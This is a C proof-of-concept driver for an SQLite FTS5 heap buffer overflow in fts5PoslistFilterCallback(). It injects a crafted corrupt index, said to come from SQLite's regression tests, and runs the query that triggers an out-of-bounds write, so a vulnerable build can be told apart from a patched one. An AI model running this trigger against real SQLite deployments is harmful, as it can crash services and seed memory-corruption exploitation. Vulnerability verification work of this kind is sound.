/*
 * FtsOverrun — SQLite FTS5 corrupt-poslist heap buffer overrun (OOB write)
 * Wildcard finding: CWE-787 heap buffer overflow in ext/fts5/fts5_index.c
 * fts5PoslistFilterCallback(), live in SQLite 3.54.1 (latest release),
 * fixed on trunk 2026-12-04 (commit fce5d43893, UNRELEASED).
 *
 * This driver crafts the exact malformed FTS5 index from SQLite's own
 * regression test (ext/fts5/test/fts5corruptC.test, case 15.x) and runs the
 * column-filtered MATCH query that triggers the overflow.
 *
 * The vulnerability: fts5PoslistFilterCallback() iterates a poslist chunk,
 * advancing `i` with fts5IndexSkipVarint() (which reads up to 9 bytes and
 * does NOT bounds-check against nChunk). A corrupt chunk of all-0x80 bytes
 * makes `i` overshoot nChunk, and the subsequent
 *   fts5BufferSafeAppendBlob(pCtx->pBuf, &pChunk[iStart], i-iStart)
 * memcpy's more bytes than the chunk/output buffer holds -> an out-of-bounds
 * read AND write. SQLite's own test comment records the ASan signature:
 * "heap-buffer-overflow WRITE of size 2052 in memcpy".
 *
 * Proof strategy (no ASan available with zig+glibc):
 *   - VULNERABLE build: the overflow corrupts glibc heap metadata; with
 *     MALLOC_CHECK_=3 glibc aborts with "malloc(): memory corruption detected"
 *     (SIGABRT). Without the check it aborts "double free or corruption".
 *   - FIXED build: the added `if( i>nChunk ){ FTS5_CORRUPT_IDX(...); break; }`
 *     detects the corrupt poslist and returns SQLITE_CORRUPT cleanly.
 */
#include "sqlite3.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* The malformed FTS5 index (verbatim from fts5corruptC.test case 15.x). */
static const char *setup_sql =
  "CREATE VIRTUAL TABLE t USING fts5(c0, c1, detail=full);"
  "INSERT INTO t(c0, c1) VALUES('a', 'x');"
  "DELETE FROM t_idx;"
  "DELETE FROM t_data;"
  "INSERT INTO t_data(id, block) VALUES(10, X'0000000001010100012A0103');"
  "INSERT INTO t_data(id, block) VALUES(5772436045825,"
  "  X'00000400023061' || X'01BF70' ||"
  "  unhex(replace(hex(zeroblob(1015)), '00', '80')) || X'04877C');"
  "INSERT INTO t_data(id, block) VALUES(5772436045826,"
  "  X'00000407' || unhex(replace(hex(zeroblob(1035)), '00', '80')));"
  "INSERT INTO t_data(id, block) VALUES(5772436045827,"
  "  X'00000803' || unhex(replace(hex(zeroblob(2055)), '00', '80')));";

static const char *trigger_sql =
  "SELECT rowid FROM t WHERE t MATCH 'c0 : a';";

int main(void) {
  sqlite3 *db = NULL;
  char *err = NULL;
  int rc;

  rc = sqlite3_open(":memory:", &db);
  if (rc) { fprintf(stderr, "open failed: %d\n", rc); return 2; }

  rc = sqlite3_exec(db, setup_sql, NULL, NULL, &err);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "setup failed (%d): %s\n", rc, err ? err : "");
    sqlite3_free(err);
    sqlite3_close(db);
    return 3;
  }
  printf("setup: crafted corrupt FTS5 index injected\n");
  fflush(stdout);

  rc = sqlite3_exec(db, trigger_sql, NULL, NULL, &err);
  if (rc != SQLITE_OK) {
    printf("QUERY_RC=%d (%s)\n", rc, err ? err : "unknown");
    if (err && strstr(err, "corruption")) printf("DETECTED_CORRUPTION\n");
    sqlite3_free(err);
  } else {
    printf("QUERY_RC=0 (query returned WITHOUT detecting corruption)\n");
  }

  sqlite3_close(db);
  return (rc == SQLITE_OK) ? 0 : 1;
}
